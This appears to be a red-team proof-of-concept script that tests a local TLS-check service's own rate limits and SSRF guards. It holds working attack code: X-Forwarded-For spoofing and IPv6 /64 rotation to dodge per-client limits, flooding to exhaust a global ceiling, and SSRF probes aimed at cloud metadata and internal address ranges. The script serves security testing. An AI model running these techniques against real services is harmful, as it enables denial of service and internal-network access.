// Round-2 red-team live PoC against the local stack started by run-live.sh.
// Loopback only: the production tlsworker resolves through dns_stub.py on 127.0.0.1, which
// answers only *.poc-attacker.eu with NON-public addresses and NXDOMAINs everything else, so
// no handshake or query can leave this host. Invalid hosts are rejected before any DNS.
// Prints "ATTACK WORKED" (finding reproduced) or "held" (control works) per probe.
const A0 = process.env.APP_NOPROXY; // TRUSTED_PROXY_HOPS=0 + QR_ALLOW_NO_PROXY=1
const A1 = process.env.APP_HOPS1; // TRUSTED_PROXY_HOPS=1 (the test plays the appending proxy)
const results = [];
const log = (id, worked, detail) => {
  results.push({ id, worked });
  console.log(`${worked ? "ATTACK WORKED" : "held         "} ${id}: ${detail}`);
};

async function create(base, host, headers = {}) {
  const res = await fetch(`${base}/api/v1/tls-check`, {
    method: "POST",
    headers: { origin: base, "content-type": "application/json", ...headers },
    body: JSON.stringify({ host }),
  });
  let body = {};
  try { body = await res.json(); } catch {}
  return { status: res.status, body };
}

async function result(base, id) {
  for (let i = 0; i < 40; i++) {
    const r = await fetch(`${base}/api/v1/tls-check/${id}`);
    if (r.status === 200) {
      const b = await r.json();
      if (b.status === "completed" || b.status === "failed") return b;
    }
    await new Promise((ok) => setTimeout(ok, 250));
  }
  return null;
}

// L1 (RT2-W2): unidentified global ceiling exhausted by junk.
{
  const statuses = {};
  for (let i = 0; i < 120; i++) {
    const s = (await create(A0, "localhost")).status;
    statuses[s] = (statuses[s] ?? 0) + 1;
  }
  const victim = await create(A0, "imds.poc-attacker.eu");
  log("L1 unidentified ceiling DoS (hops=0 + QR_ALLOW_NO_PROXY=1)", victim.status === 429,
    `attacker 120x invalid host -> ${JSON.stringify(statuses)}; unrelated visitor -> ${victim.status} ${JSON.stringify(victim.body)}`);
}

// L2 (RT2-W1): one /48 rotating /64s through a correctly appending proxy (hops=1).
{
  let ok = 0;
  for (let i = 0; i < 60; i++) {
    const r = await create(A1, "localhost", { "x-forwarded-for": `2001:db8:4801:${i.toString(16)}::1` });
    if (r.status !== 429) ok++;
  }
  let sameSlash64 = 0;
  for (let i = 1; i <= 30; i++) {
    const r = await create(A1, "localhost", { "x-forwarded-for": `2001:db8:4802:7::${i.toString(16)}` });
    if (r.status !== 429) sameSlash64++;
  }
  log("L2 /48 rotation (hops=1)", ok > 30,
    `60 requests from one /48 (one per /64): ${ok} passed the per-client limit; control: 30 from one /64 -> ${sameSlash64} passed (fix for SEC-2 holds)`);
}

// L3: SSRF end to end through web -> queue -> consumer -> PRODUCTION tlsworker -> netguard.
{
  const hosts = ["imds", "azure", "loop6", "siit", "mapped", "srv6", "unalloc", "nat64", "nat64local",
    "sixto4", "teredo", "doc3fff", "ula", "mixed"].map((h) => `${h}.poc-attacker.eu`);
  const bad = [];
  const summary = [];
  for (const [i, h] of hosts.entries()) {
    const c = await create(A1, h, { "x-forwarded-for": `192.0.2.${100 + i}` });
    if (c.status !== 202) { bad.push(`${h}:${c.status}`); continue; }
    const r = await result(A1, c.body.checkId);
    summary.push(`${h.split(".")[0]}=${r?.error ?? r?.grade ?? "none"}`);
    if (!r || r.error !== "no_public_address") bad.push(`${h}:${JSON.stringify(r)}`);
  }
  log("L3 SSRF via DNS answers (production worker)", bad.length > 0, `${summary.join(" ")}${bad.length ? " BAD " + bad.join(" ") : ""}`);
}

// L4: per-host lock attempt: 30 parallel requests for one host from 30 clients, then a visitor.
{
  const burst = await Promise.all(Array.from({ length: 30 }, (_, i) =>
    create(A1, "lockme.poc-attacker.eu", { "x-forwarded-for": `198.51.100.${i + 1}` })));
  const ids = new Set(burst.filter((b) => b.status === 202).map((b) => b.body.checkId));
  const codes = {};
  for (const b of burst) codes[b.status] = (codes[b.status] ?? 0) + 1;
  const visitor = await create(A1, "lockme.poc-attacker.eu", { "x-forwarded-for": "203.0.113.200" });
  log("L4 host-cap lock (30 parallel)", visitor.status === 429 || ids.size > 1,
    `burst -> ${JSON.stringify(codes)}, distinct checkIds=${ids.size}; visitor -> ${visitor.status}`);
}

const worked = results.filter((r) => r.worked).length;
console.log(`--- ${worked} of ${results.length} live attacks worked`);
